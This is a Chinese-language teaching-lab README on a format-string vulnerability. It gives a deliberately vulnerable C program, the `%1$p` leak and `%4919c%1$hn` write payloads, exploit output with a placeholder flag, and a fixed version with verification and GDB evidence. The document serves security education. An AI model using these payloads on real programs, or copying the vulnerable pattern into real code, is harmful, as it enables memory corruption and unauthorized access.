# 格式化字符串实验：受控写入 `g_authorized`（仅限本地教学）

> **仅限本地教学实验。** 目标程序是故意保留漏洞的教学样本，flag 是本地占位符（`flag.txt`），不是真实秘密。利用脚本只启动本仓库自己编译的 `build/format_string/vulnerable` 子进程，不连接任何远程主机。请勿把同样的代码/脚本用于未授权的真实系统。

## 1. 实验目标

1. 观察“用户输入被当成 format string”如何使 `vprintf` 读取调用者传入的 variadic 参数。
2. 用 `%1$p` 泄露 `&g_authorized`，结合 ELF 符号偏移验证 PIE 基址。
3. 在**另一个进程**中用 `%4919c%1$hn` 把 `g_authorized` 从 0 写成 `0x1337`，触发 `[+] Access granted.` 并读出本地 flag。
4. 对比修复版：`printf("You said: %s (length=%zu)\n", input, strlen(input))` 把输入当纯文本；同一 payload 不能授予访问。
5. 用 GDB 脚本展示 `vprintf` 的 format 指针来自 `main` 的输入缓冲区，且 `va_list` 的第 1 个 variadic 参数就是 `&g_authorized`。

## 2. 文件清单

| 路径 | 作用 |
| --- | --- |
| `src/format_string/vulnerable.c` | 漏洞目标：`show_banner(input, &g_authorized)` → `vprintf(fmt, ap)`；FORTIFY 关闭 |
| `src/format_string/fixed.c` | 修复目标：`printf("You said: %s (length=%zu)\n", ...)`；无变参 helper、无 `&g_authorized`；启用 PIE/Canary/FORTIFY |
| `experiments/format_string/exploit.py` | 本地利用：泄露 → 写入 → 验证授权/flag，成功返回 0 |
| `experiments/format_string/check_fixed.py` | 负向验证：把 `%1$p` 与 `%4919c%1$hn` 当数据发给修复版，确认没有授权、没有 flag、正常退出（纯标准库，不依赖 pwntools） |
| `experiments/format_string/flag.txt` | 本地占位 flag：`FLAG{format_string_lab_local_only}`（与 `vulnerable.c` 中的字符串一致；exploit 和 check_fixed 读取它做核对） |
| `experiments/format_string/gdb/inspect_vprintf.gdb` | GDB 证据：`fmt == &input`、`va_list` 第 1 个参数 == `&g_authorized` |
| `experiments/format_string/gdb/safe_input.txt` | 正常输入：`Hello from the format-string lab!` + 换行 |

构建产物：`build/format_string/vulnerable`（PIE、Canary、Full RELRO、NX、FORTIFY 关闭）、`build/format_string/fixed`（PIE、Canary、Full RELRO、NX、FORTIFY 开启）。保护选项以根 `Makefile` 与实际 ELFScope 输出为准；2026-12-29 的 Linux 实测结果见 [04-elfscope-security.log](../../reports/evidence/linux/04-elfscope-security.log) 与第 8 节。

## 3. 构建与环境

要求：Linux x86-64（Ubuntu/WSL 等）、`gcc`、`make`、`gdb`、Python 3.9+；`exploit.py` 需要 pwntools，`check_fixed.py` 只需要标准库。

```bash
# 仓库根目录
make all

# 仅构建本实验
make build/format_string/vulnerable build/format_string/fixed

python3 -m pip install -r requirements.txt   # 安装 pwntools
```

2026-12-29 在 WSL2 Ubuntu 24.04.5（GCC 13.3.0）上实际执行 `make clean all`：构建成功，两个 format_string 目标均无编译警告（[01-build.log](../../reports/evidence/linux/01-build.log)）。

**为什么 vulnerable 必须关闭 FORTIFY**：glibc 的 `_FORTIFY_SOURCE` 检查会在 `%n` 出现于可写 format string 时中止进程（通常会看到 `*** %n in writable segment detected ***`）。本实验要研究的正是“可写 format string + `%n`”，所以根 `Makefile` 对 `format_string/vulnerable` 使用 `-U_FORTIFY_SOURCE -D_FORTIFY_SOURCE=0`，且 `vulnerable.c` 在编译期做防御性检查：

```c
#if defined(__USE_FORTIFY_LEVEL) && (__USE_FORTIFY_LEVEL > 0)
#error "format_string/vulnerable must be built with FORTIFY disabled"
#endif
```

这是**刻意的教学设计**，不能为了让某个 payload “看起来成功”而给 vulnerable 打开 FORTIFY；修复版 `fixed` 则正常启用 FORTIFY。报告/README 必须解释这一点。

## 4. 漏洞原理

### 4.1 关键代码

```c
volatile unsigned long g_authorized = 0;

__attribute__((noinline))
static void show_banner(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);   /* 漏洞：fmt 完全由用户控制 */
    va_end(ap);
    putchar('\n');
}

int main(void) {
    char input[256];
    ...
    show_banner(input, &g_authorized);
    if (g_authorized == 0x1337) {
        puts("[+] Access granted.");
        puts("FLAG{format_string_lab_local_only}");
    } else {
        puts("[-] Access denied.");
    }
}
```

`show_banner` 的第 1 个 variadic 参数是 `&g_authorized`。因此在这个 format string 里：

- `%1$p`：按位置参数读取第 1 个 variadic 参数并打印为指针 → 泄露 `&g_authorized`；
- `%1$hn`：把“到目前为止已输出的字符数”的低 16 位写到第 1 个 variadic 参数指向的位置（即 `g_authorized`）；
- `%4919c`：输出 4919 个字符（宽度 4919，包含实际输出的那 1 个 `%c` 字符，即 4918 个空格 + 1 个字符）。`4919 == 0x1337`；
- 组合 `%4919c%1$hn`：先输出 4919 个字符，再把 4919 的低 16 位写入 `g_authorized`。因为 `g_authorized` 是零初始化的 `unsigned long`，高 6 字节保持 0，写完后其值就是 `0x1337`（写入过程本身只覆盖低 2 字节），随后进入授权分支。

选择 `%hn` 而不是 `%n`/`%ln`，是因为只需改低 16 位：`%hn` 写 2 字节（规范要求 `short *`），`%n` 写 4 字节（`int *`），`%ln` 写 8 字节（`long *`）。本实验把 `unsigned long *`（`&g_authorized`）传给 `%1$hn`，严格说与 `%hn` 要求的 `short *` 类型不匹配；在 Linux x86-64/glibc 上它只写 `&g_authorized` 的最低 2 字节（x86-64 为小端，高位保持 0），因此刚好把 `g_authorized` 变成 `0x1337`。这一写法依赖 glibc/x86-64 的实现细节，不是可移植保证；本次 Linux x86-64/glibc 2.39 实测成功（[11-format-exploit.log](../../reports/evidence/linux/11-format-exploit.log)），但换用其他 libc/ABI 时需要重新验证。

### 4.2 两个独立进程

`exploit.py` 默认启动两次目标：

1. **run 1（泄露）**：只发送 `%1$p`，解析地址、计算并验证 PIE 基址；目标随后输出 `[-] Access denied.` 并退出。
2. **run 2（写入）**：只发送 `%4919c%1$hn`，触发 `[+] Access granted.` 与 flag。

必须分开进程：`%4919c` 的字符计数从本次 `vprintf` 开始计算；如果把泄露用的 `%1$p` 和写入放在同一格式串/同一次输出中，计数会被前面的输出污染。分成两次也更容易分别验证“参数位置/基址”和“写入结果”。

### 4.3 PIE 基址的计算与验证

`vulnerable` 是 PIE。`%1$p` 打印的 `&g_authorized` 等于：

```text
leak = PIE_base + ELF_symbol_offset(g_authorized)
PIE_base = leak - ELF_symbol_offset(g_authorized)
```

`exploit.py` 用 pwntools 读取 `build/format_string/vulnerable` 的 `g_authorized` 符号偏移，然后：

- 检查 `(leak & 0xFFF) == (ELF_symbol_offset & 0xFFF)` 且 `base & 0xFFF == 0`（PIE 基址页对齐，低 12 位必须与符号页内偏移一致）；
- 检查基址在合理的用户态地址范围内；
- 额外尝试读取 `/proc/<pid>/maps`，找到本二进制 offset 为 0 的映射起始地址并与计算值比对；如果 `/proc` 不可用或匹配不唯一，只打印提示，不把它当作失败（必需的检查仍是 ELF 符号偏移 + 页对齐）。

注意：run 2 的写入 payload 是**地址无关**的——`%1$hn` 写的是程序自己作为第 1 个 variadic 参数传入的 `&g_authorized`，不需要把地址写进 payload。因此 run 1 验证的是“泄露/基址推算与 PIE 记账正确”，而不是 run 2 的前提条件；run 2 仍会在全新的进程里成功/失败。README 与报告应如实说明这一点。

### 4.4 受控写入的边界（重要）

本实验是**通过程序传入的指针进行受控写入**：目标地址 `&g_authorized` 由目标程序自己在 `show_banner(input, &g_authorized)` 中放进 variadic 参数 1。它**不等价于任意地址写**——攻击者并没有把任意地址放到栈上再猜测参数位置。它的价值在于演示真实的 format string 漏洞语义（`%p` 泄露、`%n`/`%hn` 写、PIE 基址推算、输出字符计数），并且参数位置是稳定、可验证的。若攻击者能把目标地址放进被读取的栈参数中，就可以推广到通用的 `fmtstr_payload`/多地址写入；该扩展属于研究报告中的讨论范围，不改变本实验“本地受控写入”的定性。

### 4.5 关于 `%4919c%1$hn` 的标准符合性（必须如实注明）

`WRITE_PAYLOAD = "%4919c%1$hn"` 在一个格式串里混用了**非位置参数**转换（`%4919c`）和**位置参数**转换（`%1$hn`）。`$` 位置参数写法本身是 **POSIX 扩展，不是 ISO C 标准的一部分**（ISO C 的 printf 格式语法里没有 `$`）；按 POSIX 的规定，同一格式串里混用位置参数和非位置参数转换是未定义行为。（在 ISO C 视角下，含 `$` 的格式串本身也不由 ISO C 定义。）此外，`%1$hn` 对 `&g_authorized`（`unsigned long *`）的写入也不是 `%hn` 规范要求的 `short *`，同样依赖 glibc/x86-64 只写低 2 字节的实现细节（见 4.1）。

本实验能依赖它，是因为目标是 **Linux x86-64 + glibc**：glibc 的解析器接受这种混合写法，并把非位置参数的 `%4919c` 按顺序对应到第 1 个 variadic 参数（正是 `&g_authorized`）；因此 `%4919c` 的字符计数和 `%1$hn` 的写入目标都落在参数 1 上。这个行为**不是可移植保证**：非 glibc（musl、BSD libc 等）或非 x86-64/SysV ABI 环境不保证相同结果，可能需要改写为全位置参数形式或调整 payload/参数布局。

`exploit.py` 没有改成别的 payload：现有 run 2 会检查 `[+] Access granted.` 是否恰好从输出的第 **4920** 字节开始（4919 个格式输出字符 + `putchar('\n')` 的 1 个字节），这既验证了 `%4919c` 确实输出了 4919 个字节，也间接验证了 glibc 混合解析在本目标上的行为；再结合 `g_authorized == 0x1337` 才出现授权行，可确认写入生效。2026-12-29 的 Linux 实测中，run 2 确实得到 `[+] Access granted.` 起始于第 4920 字节并输出 flag（[11-format-exploit.log](../../reports/evidence/linux/11-format-exploit.log)）；但这只是本次 glibc 2.39/x86-64 环境的实测结论，**不是 POSIX、ISO C 或跨 libc 的可移植保证**。

## 5. 运行 exploit

```bash
# 仓库根目录（从任意目录调用也可以，脚本按 __file__ 定位仓库根）
python3 experiments/format_string/exploit.py

# 只调试写入过程，跳过泄露/基址验证（默认必须执行两次进程）
python3 experiments/format_string/exploit.py --skip-leak-check

# 每步超时（默认 5 秒）
python3 experiments/format_string/exploit.py --timeout 10
```

### 实测输出（2026-12-29；[11-format-exploit.log](../../reports/evidence/linux/11-format-exploit.log) 摘录）

> 以下为 2026-12-29 在 WSL2 Ubuntu 24.04.5 上运行 `bash scripts/verify_linux.sh` 时 `11-format-exploit` 步骤的真实输出（为便于阅读省略了 pwntools 的 `[x]` 调试行；完整日志见链接）。**泄露地址和 PIE 基址是 ASLR 示例**：每次运行的基址不同，不能当作固定值；PID、`g_authorized` 的 ELF 符号偏移与 payload 由这次构建/运行决定。重新运行请以新日志为准。

```text
$ python3 experiments/format_string/exploit.py
[*] target    : build/format_string/vulnerable
[*] PIE       : enabled (ELF type DYN); the leak is used only to verify ASLR/PIE bookkeeping.
[*] g_authorized ELF offset : 0x4030
[*] write payload : %4919c%1$hn (4919 == 0x1337)

[*] run 1/2: leak %1$p and verify the PIE base
[+] Starting local process '/mnt/d/develop/dsh/PROGRAM/Binary-Security-Lab/build/format_string/vulnerable': pid 244
[*] %1$p leaked               : 0x63249763b030
[*] ELF g_authorized offset   : 0x4030
[*] PIE base = leak - offset  : 0x632497637000
[+] PIE base is page-aligned and its low 12 bits agree with the ELF symbol offset.
[*] /proc mapping base        : 0x632497637000
[+] /proc/<pid>/maps cross-check agrees with the leaked PIE base.

[*] run 2/2: write 0x1337 via %4919c%1$hn
[+] Starting local process '/mnt/d/develop/dsh/PROGRAM/Binary-Security-Lab/build/format_string/vulnerable': pid 245
[*] %4919c printed exactly 4919 (0x1337) bytes before putchar('\n').
[*] %1$hn therefore stored 0x1337 in g_authorized; '[+] Access granted.' begins at byte 4920.
[+] target output after the banner:
[+] Access granted.
FLAG{format_string_lab_local_only}
[+] SUCCESS: controlled write to g_authorized succeeded and the format_string lab flag was read.
[+] FLAG: FLAG{format_string_lab_local_only}
```

本次 `11-format-exploit` 步骤 PASS：run 1 的 `%1$p` 泄露与 `/proc/<pid>/maps` 基址交叉检查一致；run 2 的 `[+] Access granted.` 从第 4920 字节开始并读出 flag。泄露地址 `0x63249763b030` 与基址 `0x632497637000` 是**这一次运行的 ASLR 示例**，其他运行会变化（[11 日志](../../reports/evidence/linux/11-format-exploit.log)）。

补充说明：

- 终端里目标输出在 `[+] Access granted.` 之前会有一行约 4919 个字符的“空白”（4918 个空格 + `%c` 打印的 1 个字符 + 换行）。脚本**不会**把这 4919 个字节原样打印到自己的输出中（只打印从 `[+] Access granted.` 开始的后半段），以免刷屏；字节数由 `raw.find(ACCESS_GRANTED) == 4920` 检查。
- `%c` 打印的字符取自 `&g_authorized` 的低字节，可能是空格以外的字节（甚至可能是换行或 NUL）。所以校验按**字节偏移**而不是按行切分；这一点已在 run 2 的检查中处理。
- `/proc/<pid>/maps` 交叉检查是可选的额外证据；如果容器/环境屏蔽 `/proc`，脚本会打印“unavailable or ambiguous”并继续依赖 ELF 符号偏移 + 页对齐。`scripts/verify_linux.sh` 的 `11-format-exploit` 步骤检查 `[+] Access granted.` 与 `FLAG{format_string_lab_local_only}`。
- `--skip-leak-check` 会跳过 run 1 和 PIE 基址验证，仅执行 run 2；此时脚本仍然检查 4920 字节偏移和授权/flag。默认（不带该参数）必须执行泄露验证。

### 失败时如何诊断

`exploit.py` 在以下情况返回 1 并给出目标输出尾部、退出码与建议的 GDB 脚本：

- 目标没有打印 `Enter banner text: `；
- run 1 没打印 `[-] Access denied.`、没找到十六进制指针（`%1$p` 未按 arg 1 读取）、或 PIE 基址页对齐/低 12 位检查失败；
- run 2 没同时出现 `[+] Access granted.` 与 flag 文件中的 flag；
- `[+] Access granted.` 不是从第 4920 字节开始（说明输出的字符数不是 4919，或输出的起点/参数布局与预期不同）。

排查要点（也见第 8 节）：

```bash
# 看 vprintf 的 format 与第 1 个 variadic 参数
gdb -q -batch -x experiments/format_string/gdb/inspect_vprintf.gdb \
  --args build/format_string/vulnerable
```

常见原因：`show_banner(input, &g_authorized)` 的参数顺序被改；`g_authorized` 初值不是 0；检查条件是 `== 0x1337` 而不是别的值；FORTIFY 被意外打开（`%n` 会被 glibc 拒绝）；目标不是 PIE 或 `g_authorized` 符号被 strip（脚本读不到符号偏移）。不要通过在 exploit 里硬编码地址或放大计数范围来“修好”失败；先用 GDB 和源码确认参数位置与计数。

## 6. `check_fixed.py`：修复版负向验证

```bash
python3 experiments/format_string/check_fixed.py
python3 experiments/format_string/check_fixed.py --timeout 5
```

它做什么：

1. 只依赖 Python 标准库（不导入 pwntools）；读取 `experiments/format_string/flag.txt` 作为要排除的本地 flag。
2. 向 `build/format_string/fixed` 依次发送两个探针（每个都在独立进程、并自动追加换行以适配 `fgets`）：
   - `%1$p`（泄露探针）；
   - `%4919c%1$hn`（写入探针）。
3. 每个探针都用 `subprocess.communicate(input=..., timeout=...)` 限时等待；**超时会 `kill()` 子进程并判失败**，不会挂起。
4. 每个探针要求：退出码 0；输出不含 `[+] Access granted.`、不含 `Access granted`、不含本地 flag；包含 `[-] Access denied.`；包含 `You said:` 且 payload 文本原样出现在输出中（证明输入被当作数据回显，而非 format string）。
5. 全部满足才打印 `[+] PASS: ...` 并返回 0。**成功路径不输出任何获胜标记。**

修复版 `fixed.c` 不再有 `show_banner` 的变参调用，也没有 `&g_authorized` 暴露；它执行：

```c
printf("You said: %s (length=%zu)\n", input, strlen(input));
puts("[-] Access denied.");
```

所以 `%4919c%1$hn` 只会被当作 11 个普通字符回显（`length=11`），不会输出 4919 个空格，更不会写内存。

### 实测输出（2026-12-29；[12-format-fixed-check.log](../../reports/evidence/linux/12-format-fixed-check.log) 摘录）

```text
$ python3 experiments/format_string/check_fixed.py
[*] fixed-target negative control
[*] fixed target : build/format_string/fixed
[*] timeout      : 5.0s
[*] probe: leak probe -> %1$p
[*] exit code: 0
[*] target output:
Enter banner text: You said: %1$p (length=4)
[-] Access denied.
[+] leak probe: input echoed literally as data; denial path only.
[*] probe: write probe -> %4919c%1$hn
[*] exit code: 0
[*] target output:
Enter banner text: You said: %4919c%1$hn (length=11)
[-] Access denied.
[+] write probe: input echoed literally as data; denial path only.
[+] PASS: both payloads were echoed as ordinary data; the fixed target exited normally and only the denial path was printed.
```

2026-12-29 的 `12-format-fixed-check` 步骤实际得到上述输出并通过：两个探针都逐字回显（`length=4` / `length=11`）、只走 `[-] Access denied.`、退出码 0；日志中不含 `[+] Access granted.` 或 flag（[12 日志](../../reports/evidence/linux/12-format-fixed-check.log)）。

说明：`[+] Access granted.` 在本实验中是“获胜标记”；上面的 check 成功输出里没有它，也没有 flag。文本中的 `Access granted` 只可能出现在失败诊断里（例如修复版真的被绕过的回归情况）。

**这个负向检查的边界（重要）**：`check_fixed.py` 只证明**这两个给定探针**（`%1$p` 与 `%4919c%1$hn`）被修复版当作普通数据回显、没有触发授权；它不证明修复版对所有可能的输入、其他格式串或任意攻击都安全，也不是对“修复版完全不可利用”的完整证明。修复版的设计性修复是把输入只作为 `printf` 的 `%s` 参数、移除 `&g_authorized` 与变参 helper，并启用 PIE/Canary/FORTIFY；这些由源码、构建 flags 和 ELFScope 保护矩阵共同说明。

## 7. GDB 证据

命令从**仓库根目录**执行（脚本里的 `run < experiments/...` 使用相对当前目录的路径）。脚本不依赖源码行号：断点是 `show_banner` 与 `vprintf` 符号。

```bash
mkdir -p reports/evidence/linux

gdb -q -batch -x experiments/format_string/gdb/inspect_vprintf.gdb \
  --args build/format_string/vulnerable \
  > reports/evidence/linux/15-gdb-format.log 2>&1
```

`scripts/verify_linux.sh` 已以此方式执行步骤 15，并检查日志里的 sentinel。

### 7.1 `inspect_vprintf.gdb` 的步骤与实测观察（2026-12-29；[15-gdb-format.log](../../reports/evidence/linux/15-gdb-format.log)）

输入：`safe_input.txt` = `Hello from the format-string lab!\n`（正常文本，不是利用 payload）。

> 以下数值来自 15 日志中的这一次 GDB 运行；GDB 进程与第 5 节的 exploit 进程相互独立，PIE/栈地址因 ASLR 不同而不会与 11 日志相同。

1. `break show_banner`，运行；本次停在 `show_banner` 序言之后（`0x555555555286`），`fmt=0x7fffffffe450`，打印 `bt`、`info args`。
2. `up` 到 `main`，记录 `$input_addr = &input`；本次 `main` 的 `input[]` 缓冲区地址也是 `0x7fffffffe450`，再 `down` 回 `show_banner`。
3. `break *vprintf`，`continue` 到 `vprintf` 入口（本次断点在 `0x7ffff7c82930`）：
   - `bt` 显示 `show_banner` 调用 `vprintf`；
   - `$rdi = 0x7fffffffe450`，等于 `$input_addr`（format 指针就是 `main` 的输入缓冲区，不是字面量）；
   - `x/s $rdi` 显示 `Hello from the format-string lab!`。
4. `up` 回 `show_banner`，检查 `va_list`：
   - `p/x fmt = 0x7fffffffe450`，与 `$input_addr` 一致；
   - `ap` 为 x86-64 SysV 布局，本次字段为 `gp_offset = 0x8`、`fp_offset = 0x30`、`overflow_arg_area = 0x7fffffffe450`、`reg_save_area = 0x7fffffffe390`；`fmt` 占用了一个整数参数寄存器，因此第 1 个 variadic 参数从 `reg_save_area + 8` 开始；
   - `*(void **)((char *)ap[0].reg_save_area + ap[0].gp_offset) = 0x555555558030`，等于 `&g_authorized`（本次 `p/x &g_authorized` 也是 `0x555555558030`；该运行是独立进程，数值与 11 日志不同）。
5. 最后做两个断言：
   - `fmt == &input`（`show_banner` 的 format 实参就是 `main` 的输入缓冲区）；
   - 第 1 个 variadic 参数 == `&g_authorized`。
   本次两者都满足，脚本输出 sentinel：`=== GDB_EVIDENCE_OK: format_string ===`；否则会打印 `=== GDB_EVIDENCE_FAIL: ... ===` 并 `quit 1`（非 0 退出）。

为什么用 `break *vprintf`：直接断在符号的函数入口，`$rdi` 仍保存 format 指针。如果写成 `break vprintf`，在带 libc 调试信息的系统上 GDB 可能停在序言之后，此时 `rdi` 可能已被复用，`$rdi == &input` 的观察就不可靠。`break *vprintf` 避免了这个依赖。**注意**：若停在 PLT 桩而不是 libc 函数入口，`bt` 的帧名可能略有不同（例如 `vprintf@plt`），但 `$rdi` 仍是 format 参数，`up` 仍应回到 `show_banner`；这属于 GDB/链接方式差异，最终以 sentinel 为准。

**平台限制与实测结论**：脚本里的 `ap[0].gp_offset` 等字段是 **x86-64 SysV ABI** 的 `va_list` 布局。Linux x86-64/glibc 2.39 本次实测通过并输出了 sentinel；非 x86-64 或使用不同 `va_list` 实现的平台（例如 MinGW 把 `va_list` 定义为 `char *`）不适用，脚本会在这些字段处失败。Windows PE 上的 GDB 干跑（补充证据，不是 Linux）正是在 `ap[0].gp_offset` 处失败的，不能替代本次 Linux 结果。

## 8. 验证状态（诚实记录）

- **Linux 实测（2026-12-29，WSL2 Ubuntu 24.04.5）**：实际运行 `bash scripts/verify_linux.sh`，结果为 **`RESULT: PASS (26 checks passed, 0 failed)`**；[summary.txt](../../reports/evidence/linux/summary.txt) 记录 `passed: 26`、`failed: 0`。环境为 Ubuntu 24.04.5 LTS、内核 6.18.58.1-microsoft-standard-WSL2、GCC 13.3.0、glibc 2.39、GDB 15.1（加载 pwndbg）、pwntools 4.15.1、ASLR=2（[00-environment.log](../../reports/evidence/linux/00-environment.log)）。与本实验相关的实测：
  - `make clean all` 成功，两个 format_string 目标无编译警告（[01-build.log](../../reports/evidence/linux/01-build.log)）。ELFScope 保护矩阵与设计一致：vulnerable = PIE enabled / NX enabled / Canary enabled / RELRO full / FORTIFY disabled / stripped no；fixed = 除 FORTIFY enabled 外相同（[04-elfscope-security.log](../../reports/evidence/linux/04-elfscope-security.log)）。
  - exploit：`g_authorized` 的 ELF 符号偏移为 `0x4030`；run 1 泄露 `0x63249763b030`、推导 PIE base `0x632497637000`（与 `/proc/<pid>/maps` 一致；两者是这次运行的 ASLR 示例）；run 2 通过 `%4919c%1$hn` 使 `[+] Access granted.` 恰从第 4920 字节开始并输出 `FLAG{format_string_lab_local_only}`；exploit 脚本退出码 0（[11-format-exploit.log](../../reports/evidence/linux/11-format-exploit.log)）。
  - 修复版负向检查：`%1$p` 与 `%4919c%1$hn` 两个探针分别以 `length=4` / `length=11` 逐字回显，仅输出 `[-] Access denied.`，目标退出码 0、脚本 PASS；日志无 `[+] Access granted.` 与 flag（[12-format-fixed-check.log](../../reports/evidence/linux/12-format-fixed-check.log)）。该检查只对这两个给定探针有效，边界见第 6 节。
  - GDB：`inspect_vprintf.gdb` sentinel PASS；`break *vprintf` 停在 `__vprintf`，`$rdi` 等于输入缓冲区地址；`up` 后 `va_list` 的第 1 个 variadic 参数（`reg_save_area + gp_offset = 0x7fffffffe390 + 0x8`）等于 `&g_authorized`（`0x555555558030`）（[15-gdb-format.log](../../reports/evidence/linux/15-gdb-format.log)）。
  - 以上地址/PID 是这一次运行的观测；ASLR 会让每次运行的 PIE/栈地址变化。重跑请以新日志为准。
- **静态审查**：`vulnerable.c` 的 FORTIFY 编译期守卫、`fixed.c` 的 `%s` 回显与多转换 `printf` 字面量（用于让 FORTIFY 生成 `__printf_chk` 符号）、`exploit.py` 的双进程/4920 字节偏移检查、`check_fixed.py` 的纯标准库/超时处理均已人工复核；这些与上面的 Linux 实测互相印证，但不替代实测日志。
- **补充（非 Linux）：Windows PE 干跑与 C 语法检查**：在 Windows 开发机上用 TDM-GCC 9.2.0 对 C 文件做 `-fsyntax-only`（退出码 0；证据 [windows-c-syntax-check.txt](../../reports/evidence/windows-c-syntax-check.txt)），并编译 PE 烟雾目标（另有一份开启 PIE/canary 的 PE 变体因缺少 MinGW 运行库 DLL 在启动时报 `0xc0000135`，未用于烟雾测试）。Windows GDB 8.3.1 运行 `inspect_vprintf.gdb` 时能停在 `show_banner` 并确认 `fmt` 与 `input` 地址相同，但随后在 `ap[0].gp_offset` 处因 MinGW 的 `va_list` 是 `char *` 而报错（退出码 1），**没有** sentinel。这只是 Windows PE 上的命令/断点烟雾测试，**不是 Linux ELF 或 SysV ABI 验证**；`$rdi == &input`、SysV `va_list` 字段、`&g_authorized` 断言和 sentinel 的结论来自上面的 Linux 15 日志。汇总见 [windows-gdb-pe-dryrun.txt](../../reports/evidence/windows-gdb-pe-dryrun.txt)。
- **必须保留的边界**：成功依赖本目标上的 glibc/x86-64 实现细节（混合位置/非位置参数解析、`%1$hn` 对 `unsigned long *` 只写低 2 字节）；`%hn` 的规范参数类型是 `short *`，这里的类型不匹配；这些都不是 POSIX/ISO C 或跨 libc 的可移植保证。负向检查只对给定 payload 有效；Windows PE 结果只是补充证据；GDB 的 FAIL 分支没有被专门触发测试；以上结论以 2026-12-29 这一次 26 项 PASS 的日志为准，重新运行/换环境需重新验证。

## 9. 故障排查

| 现象 | 排查 |
| --- | --- |
| run 2 输出没有 `Access granted` | 确认 `show_banner(input, &g_authorized)` 中 `&g_authorized` 是第 1 个 variadic 参数；确认 `g_authorized` 初值 0、判定 `== 0x1337`；确认 FORTIFY 关闭（否则 `%n` 可能被 glibc 拒绝并中止，常见提示 `%n in writable segment`）；用 GDB 脚本确认参数位置 |
| `%1$p` 输出 `(nil)` / 没有十六进制指针 | 检查 `show_banner` 是否真的用 `vprintf(fmt, ap)`，以及 `va_start(ap, fmt)` 是否正确；确认没有把 `fmt` 改成常量字符串 |
| 基址检查失败 | 确认解析的是当前 `build/format_string/vulnerable`；确认 `g_authorized` 符号存在；`/proc` 交叉检查失败只打印提示，不应导致脚本失败（除非脚本代码被改） |
| `Access granted.` 不在第 4920 字节 | 确认写入 payload 是 `%4919c%1$hn`（4919 而不是 4918/4920）；确认没有把泄露输出混进同一次 `vprintf`；glibc 版本/平台不同请以 GDB 证据和实际输出为准 |
| 目标似乎被执行了 `%n` 保护中止 | 检查根 `Makefile` 是否对 `format_string/vulnerable` 保持 `-U_FORTIFY_SOURCE -D_FORTIFY_SOURCE=0`，以及源码的 `#error` 守卫；不要在 vulnerable 里打开 FORTIFY（那会改变实验性质） |
| `pwn` 导入失败 | `python3 -m pip install -r requirements.txt`（或 `python3 -m pip install 'pwntools>=4.12,<5.0'`） |
| `check_fixed.py` 报 `fixed target not found` | 先 `make all`；需要 Linux 构建的 `build/format_string/fixed` |
| `check_fixed.py` 超时 | 正常修复版应立即退出；默认超时 5 秒，可用 `--timeout 10`；超时会 kill 并判失败 |
| GDB 在 `ap[0].gp_offset` 报错 | 确认是 Linux x86-64 目标（SysV `va_list`）且 `show_banner` 未被内联/优化掉；非 x86-64 平台不适用 |
| `flag.txt` 与源码中 flag 不一致 | 修改源码里的占位 flag 时同步更新 `experiments/format_string/flag.txt`；exploit 以文件内容作为期望值核对输出 |

## 10. 与 `scripts/verify_linux.sh` 的对应关系

| verify 步骤 | 证据 | 结果 |
| --- | --- | --- |
| `11-format-exploit` | [11-format-exploit.log](../../reports/evidence/linux/11-format-exploit.log) | PASS：泄露与 `/proc` 基址一致；`[+] Access granted.` 始于字节 4920；输出 flag |
| `12-format-fixed-check` | [12-format-fixed-check.log](../../reports/evidence/linux/12-format-fixed-check.log) | PASS：两个探针逐字回显（length=4 / length=11），仅 Access denied，退出码 0；不含 `[+] Access granted.` |
| `15-gdb-format` | [15-gdb-format.log](../../reports/evidence/linux/15-gdb-format.log) | PASS：sentinel `GDB_EVIDENCE_OK: format_string` |

以上结果来自 2026-12-29 的 Linux 实测，汇总见 [summary.txt](../../reports/evidence/linux/summary.txt)（`passed: 26`、`failed: 0`）。本文档中的泄露地址、基址与 GDB 地址只代表各自那次运行；重跑后请以新日志核对并更新相关数值，不要把 ASLR 示例当成固定常量。
